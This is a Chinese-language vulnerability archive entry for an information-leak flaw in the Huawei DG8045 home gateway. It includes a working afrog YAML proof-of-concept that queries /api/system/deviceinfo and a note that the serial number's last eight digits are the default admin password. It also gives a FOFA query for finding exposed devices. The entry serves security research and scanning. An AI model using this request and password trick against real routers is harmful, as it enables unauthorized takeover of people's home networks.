---
title: 'huawei-dg8045-home-gateway-password-leakage: Huawei DG8045 deviceinfo 信息泄漏漏洞'
cve: ''
severity: 高危
type: ''
vendor: 华为
product: Huawei DG8045
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/huawei-dg8045-home-gateway-password-leakage.yaml
biupoc_url: https://poc.biu.life/ti/vLkBiO718PWPjfb7I6aFrrdO01KCA3d0BCk_DWqflXsTNmKstWjl-7al44OKV9yIWZCQiP9KSAfRblEOh7gpxoUAWPnnvTshK_Jt6v0_9u0sQaBMT1oCd31-RObF0V0TqNXanaIyzSsMBA
references:
- https://github.com/hktalent/MyDocs/blob/main/Huawei%20DG8045%20deviceinfo%20%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/1579.html
- https://www.exploit-db.com/exploits/50701
- https://apisecurity.io/issue-142-api-vulnerabilities-coursera-huawei-graphql-rate-limiting-discovery/
- https://securityaffairs.com/79115/hacking/huawei-router-flaw.html
- https://github.com/ping-0day/templates/blob/main/huawei-dg8045-auth-bypass.yaml
- https://www.linkedin.com/pulse/api-exploits-week-january-31st-huawei-zoho-dpd-auth-bypass-novikov
- https://github.com/Zeyad-Azima/Huawei_Thief
- https://github.com/minanagehsalalma/huawei-dg8045-hg630-hg633-Config-file-decryption-and-password-decode
---

# huawei-dg8045-home-gateway-password-leakage: Huawei DG8045 deviceinfo 信息泄漏漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vLkBiO718PWPjfb7I6aFrrdO01KCA3d0BCk_DWqflXsTNmKstWjl-7al44OKV9yIWZCQiP9KSAfRblEOh7gpxoUAWPnnvTshK_Jt6v0_9u0sQaBMT1oCd31-RObF0V0TqNXanaIyzSsMBA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Huawei DG8045
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Huawei DG8045 deviceinfo api接口存在信息泄漏漏洞，攻击者通过泄漏的信息可以获得账号密码登录后台。------------ SerialNumber 后8位即为初始密码------------fofa: app="DG8045-Home-Gateway-DG8045"

## PoC

```yaml
id: huawei-dg8045-home-gateway-password-leakage

info:
  name: Huawei DG8045 deviceinfo 信息泄漏漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    Huawei DG8045 deviceinfo api接口存在信息泄漏漏洞，攻击者通过泄漏的信息可以获得账号密码登录后台。
    ------------ SerialNumber 后8位即为初始密码------------
    fofa: app="DG8045-Home-Gateway-DG8045"
  tags: huawei,disclosure
  created: 2023/10/29

rules:
  r0:
    request:
      method: GET
      path: /api/system/deviceinfo
    expression: response.status == 200 && response.body.bcontains(b'"DeviceName":') && response.body.bcontains(b'"SerialNumber":')
expression: r0()
```

独立文件：[`pocs/2025/2025_huawei-dg8045-home-gateway-password-leakage-huawei-dg8045-deviceinfo-信息泄漏漏洞.yaml`](../../pocs/2025/2025_huawei-dg8045-home-gateway-password-leakage-huawei-dg8045-deviceinfo-信息泄漏漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/huawei-dg8045-home-gateway-password-leakage.yaml
- https://github.com/hktalent/MyDocs/blob/main/Huawei%20DG8045%20deviceinfo%20%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/1579.html
- https://www.exploit-db.com/exploits/50701
- https://apisecurity.io/issue-142-api-vulnerabilities-coursera-huawei-graphql-rate-limiting-discovery/
- https://securityaffairs.com/79115/hacking/huawei-router-flaw.html
- https://github.com/ping-0day/templates/blob/main/huawei-dg8045-auth-bypass.yaml
- https://www.linkedin.com/pulse/api-exploits-week-january-31st-huawei-zoho-dpd-auth-bypass-novikov
- https://github.com/Zeyad-Azima/Huawei_Thief
- https://github.com/minanagehsalalma/huawei-dg8045-hg630-hg633-Config-file-decryption-and-password-decode
